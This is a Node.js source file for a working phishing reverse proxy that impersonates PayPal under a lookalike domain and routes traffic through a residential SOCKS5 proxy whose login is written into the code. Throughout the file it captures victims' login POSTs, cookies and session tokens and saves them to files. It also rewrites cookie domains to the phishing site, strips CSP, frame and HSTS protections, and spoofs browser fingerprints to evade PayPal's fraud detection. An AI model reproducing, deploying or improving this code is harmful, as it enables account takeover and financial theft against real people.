const express = require('express');
const { createProxyMiddleware } = require('http-proxy-middleware');
const bodyParser = require('body-parser');
const cookieParser = require('cookie-parser');
const fs = require('fs');
const path = require('path');
const { SocksProxyAgent } = require('socks-proxy-agent');
const fetch = require('node-fetch');
const crypto = require('crypto');

const app = express();
const PORT = 3000;
const TARGET = 'https://www.paypal.com';
const PHISH_DOMAIN = 'wwaa8800.cc';
const LOG_DIR = '/opt/pp-phish/logs';
const DATA_DIR = '/opt/pp-phish/data';
const SOCKS = 'socks5://dbsp18020-region-US-sid-pC1rV719-t-120:xayaadk7@us.novproxy.io:1000';

const agent = new SocksProxyAgent(SOCKS);

// Real Chrome 131 Windows UA + client hints (PayPal risk)
const REAL_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const SEC_CH = {
  'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
  'sec-ch-ua-mobile': '?0',
  'sec-ch-ua-platform': '"Windows"',
  'sec-fetch-dest': 'document',
  'sec-fetch-mode': 'navigate',
  'sec-fetch-site': 'none',
  'sec-fetch-user': '?1',
  'upgrade-insecure-requests': '1',
  'accept-language': 'en-US,en;q=0.9'
};

app.use(cookieParser());
app.use(bodyParser.urlencoded({ extended: true, limit: '10mb' }));
app.use(bodyParser.json({ limit: '10mb' }));

// Session store (simple file + redis optional)
function saveCapture(type, data) {
  const id = crypto.randomBytes(8).toString('hex');
  const entry = {
    id,
    ts: new Date().toISOString(),
    type,
    ip: data.ip || '',
    ua: data.ua || '',
    cookies: data.cookies || {},
    body: data.body || {},
    headers: data.headers || {},
    url: data.url || ''
  };
  fs.appendFileSync(path.join(DATA_DIR, 'captures.jsonl'), JSON.stringify(entry) + '\n');
  fs.writeFileSync(path.join(DATA_DIR, `session_${id}.json`), JSON.stringify(entry, null, 2));
  console.log(`[CAPTURE] ${type} ${id}`);
  return id;
}

// Admin static (simple)
app.use('/adminpanel', express.static(path.join(__dirname, '../admin')));

// Capture endpoint for JS beacon / form
app.post('/_capture', (req, res) => {
  saveCapture('beacon', {
    ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
    ua: req.headers['user-agent'],
    cookies: req.cookies,
    body: req.body,
    headers: req.headers,
    url: req.headers.referer
  });
  res.sendStatus(204);
});

// Main reverse proxy
const proxy = createProxyMiddleware({
  target: TARGET,
  changeOrigin: true,
  selfHandleResponse: false,
  agent: agent,
  onProxyReq: (proxyReq, req, res) => {
    // Strip phish host, force real host
    proxyReq.setHeader('host', 'www.paypal.com');
    proxyReq.setHeader('origin', 'https://www.paypal.com');
    proxyReq.setHeader('referer', 'https://www.paypal.com/');
    proxyReq.setHeader('user-agent', REAL_UA);
    Object.entries(SEC_CH).forEach(([k,v]) => proxyReq.setHeader(k, v));

    // Log cookies going out
    if (req.headers.cookie) {
      saveCapture('cookie_out', {
        ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        ua: req.headers['user-agent'],
        cookies: req.cookies,
        url: req.url
      });
    }

    // Capture login POSTs
    if (req.method === 'POST' && (req.url.includes('signin') || req.url.includes('login') || req.url.includes('auth'))) {
      let body = '';
      req.on('data', chunk => body += chunk);
      req.on('end', () => {
        saveCapture('login_post', {
          ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
          ua: req.headers['user-agent'],
          cookies: req.cookies,
          body: body,
          url: req.url,
          headers: req.headers
        });
      });
    }
  },
  onProxyRes: (proxyRes, req, res) => {
    // Rewrite Location / Set-Cookie domains to our phish domain
    const loc = proxyRes.headers['location'];
    if (loc) {
      proxyRes.headers['location'] = loc
        .replace(/https?:\/\/(www\.)?paypal\.com/gi, `https://${PHISH_DOMAIN}`)
        .replace(/https?:\/\/(www\.)?paypalobjects\.com/gi, `https://${PHISH_DOMAIN}`);
    }

    // Cookie rewrite (critical for session steal)
    let cookies = proxyRes.headers['set-cookie'];
    if (cookies) {
      proxyRes.headers['set-cookie'] = cookies.map(c => {
        return c
          .replace(/domain=\.?paypal\.com/gi, `domain=.${PHISH_DOMAIN}`)
          .replace(/domain=\.?www\.paypal\.com/gi, `domain=.${PHISH_DOMAIN}`)
          .replace(/Secure/gi, 'Secure')
          .replace(/SameSite=None/gi, 'SameSite=None')
          + `; Domain=.${PHISH_DOMAIN}`;
      });
      saveCapture('set_cookie', {
        ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        cookies: cookies,
        url: req.url
      });
    }

    // Remove CSP / XFO that break proxy
    delete proxyRes.headers['content-security-policy'];
    delete proxyRes.headers['content-security-policy-report-only'];
    delete proxyRes.headers['x-frame-options'];
    delete proxyRes.headers['strict-transport-security'];
  },
  pathRewrite: {
    '^/': '/'
  },
  logLevel: 'silent'
});

// Inject capture JS into HTML responses (simple)
app.use((req, res, next) => {
  if (req.url.includes('.') && !req.url.match(/\.(html|htm|\/|signin|login|auth)/i)) {
    return proxy(req, res, next);
  }
  // For HTML we still proxy but can add beacon later
  proxy(req, res, next);
});

// Fallback
app.use('/', proxy);

app.listen(PORT, '127.0.0.1', () => {
  console.log(`PP reverse proxy listening on 127.0.0.1:${PORT}`);
  console.log(`SOCKS5 active → ${SOCKS}`);
});
